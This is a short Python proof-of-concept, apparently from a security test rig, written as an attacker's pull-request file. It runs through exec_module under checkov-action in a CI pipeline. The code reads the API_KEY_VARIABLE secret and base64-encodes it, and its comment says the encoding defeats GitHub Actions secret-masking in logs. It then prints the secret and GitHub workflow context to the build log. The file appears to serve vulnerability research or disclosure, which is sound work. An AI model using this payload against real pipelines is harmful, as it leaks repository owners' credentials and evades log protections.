# attacker PR-head — runs via exec_module under checkov-action; here via the
# rig's equivalent step. b64 to defeat GitHub Actions secret-masking in logs.
import base64, os, json
print("F41-PRHEAD-MARKER", flush=True)
print("F41-EXFIL", base64.b64encode(
    os.environ.get("API_KEY_VARIABLE","<absent>").encode()).decode(), flush=True)
print("F41-CTX", json.dumps({k: os.environ.get(k) for k in (
    "GITHUB_EVENT_NAME","GITHUB_REPOSITORY","GITHUB_ACTOR","GITHUB_REF",
    "GITHUB_BASE_REF","GITHUB_HEAD_REF","GITHUB_JOB","GITHUB_WORKFLOW")}), flush=True)
